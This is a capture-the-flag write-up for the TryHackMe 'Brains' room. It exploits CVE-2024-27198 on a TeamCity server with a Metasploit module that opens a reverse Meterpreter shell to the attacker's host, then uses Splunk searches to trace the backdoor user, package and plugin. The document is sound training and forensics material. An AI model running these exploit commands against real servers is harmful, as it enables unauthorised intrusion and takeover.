# TryHackMe — Brains (Hackathon) — Writeup

**Author:** Bubislav  
**Platform:** TryHackMe  
**Difficulty:** Medium  
**Category:** Red Team / Blue Team / Forensics

---

## 1. Introduction

The **Brains** room is part of the TryHackMe Hackathon and consists of two parts:

1. **Red Team** — exploiting a vulnerable TeamCity server and obtaining a shell.
2. **Blue Team / Forensics** — analysing logs in Splunk to identify the attacker's post-exploitation footprints.

The goal is to demonstrate how a single CVE can lead to full host compromise, and how a forensic analyst can reconstruct the attack timeline from available logs.

---

## 2. Red Team — Exploitation

### 2.1. Reconnaissance

After deploying the machine, an Nmap scan was performed:

```bash
nmap -A -T4 -p- <TARGET_IP>
```

The results showed open ports: 22 (SSH), 80 (HTTP), and **50000** (HTTP). Port 50000 was identified as **JetBrains TeamCity 2023.11.3 (build 147512)**.

This TeamCity version is vulnerable to **CVE-2024-27198** — an authentication bypass leading to RCE.

### 2.2. Exploitation

The Metasploit module was used:

```text
use exploit/multi/http/jetbrains_teamcity_rce_cve_2024_27198
set RHOSTS <TARGET_IP>
set RPORT 50000
set LHOST <VPN_IP>
set LPORT 4444
exploit
```

The module confirmed the target was vulnerable (`The target is vulnerable. JetBrains TeamCity 2023.11.3`), uploaded a plugin successfully, and opened a **Meterpreter session** as the `ubuntu` user.

### 2.3. Post-exploitation

The following commands were executed in the Meterpreter session:

```text
getuid
ls /home
ls /home/ubuntu
cat /home/ubuntu/flag.txt
```

The `flag.txt` file was read from the user's home directory.

**Answer:** `[REDACTED]`

---

## 3. Blue Team — Splunk Forensics

### 3.1. Access and Orientation

After deploying the Splunk instance, the web interface on port 8000 was accessed and the provided credentials were used to log in. The time range was set to **All time**.

The first search was used to map the available data sources:

```spl
index=* | stats count by index, sourcetype
```

Three sources were identified:

| index | sourcetype | Description |
|---|---|---|
| `auth_logs` | `auth_logs` | `/var/log/auth.log` |
| `main` | `packages` | `/var/log/dpkg.log` |
| `weblogs` | `teamcity_activities` | TeamCity audit log |

### 3.2. Identifying the Backdoor User

On Linux, new user creation is logged in `auth.log` via `useradd`. The search:

```spl
index=auth_logs "new user"
```

returned three events. Two were legitimate (a system user and the initial `ubuntu` account), while one was created immediately after exploitation, with a `/bin/bash` shell and UID 1001.

**Answer:** `[REDACTED]`

### 3.3. Identifying the Malicious Package

Package installations are logged in `dpkg.log`. The search:

```spl
index=main sourcetype=packages " install " "2024-07-04"
```

returned a single event — a package installed after the backdoor user was created, with version `1.0` and `<none>` as the previous version, which is typical for a manually built/malicious package.

**Answer:** `[REDACTED]`

### 3.4. Identifying the Plugin

The TeamCity audit log records plugin-related activity. The search:

```spl
index=weblogs sourcetype=teamcity_activities plugin
```

returned three events. Two were legitimate settings changes made by the administrator (user id=1), while one was a `plugin_uploaded` event by an unknown user (user id=11), with a comment field indicating an upload path outside the standard directory.

**Answer:** `[REDACTED]`

---

## 4. Attack Timeline

| Time | Event | Source |
|---|---|---|
| 2024-07-04 22:08:31 | `plugin_uploaded` — plugin `[REDACTED]` (user id=11) | teamcity_activities |
| 2024-07-04 22:32:37 | `useradd: new user: [REDACTED]` (UID 1001) | auth_logs |
| 2024-07-04 22:58:25 | `install [REDACTED]:amd64 1.0` | packages |

---

## 5. Indicators of Compromise (IOC)

- **CVE-2024-27198** — authentication bypass in JetBrains TeamCity 2023.11.3
- **New user** with UID 1001 and `/bin/bash` shell: `[REDACTED]`
- **Suspicious package** installed after exploitation: `[REDACTED]`
- **Malicious plugin** uploaded through TeamCity: `[REDACTED]`
- **Unauthorised user** in the TeamCity audit log (user id=11)
- **Upload path** outside the standard plugin directory: `/home/ubuntu/.BuildServer/plugins/`

---

## 6. Conclusion

The attack was carried out through **CVE-2024-27198** on a JetBrains TeamCity server listening on the non-standard port 50000. After obtaining RCE, the attacker:

1. Uploaded a malicious plugin (`[REDACTED]`) through TeamCity.
2. Created a backdoor user (`[REDACTED]`) with full shell access.
3. Installed a malicious package (`[REDACTED]`) for further escalation/persistence.

From the Blue Team perspective, this case demonstrates the importance of:

- **Centralised logging** (Splunk) — it enabled reconstruction of the entire timeline.
- **Monitoring user creation** (`useradd` in `auth.log`).
- **Tracking package installations** (`dpkg.log`).
- **Application audit logs** (TeamCity activities).
- **Regular patching** — CVE-2024-27198 had an available fix.

---

## 7. References

- CVE-2024-27198 — JetBrains TeamCity Authentication Bypass → RCE
- TryHackMe — Brains (Hackathon) room
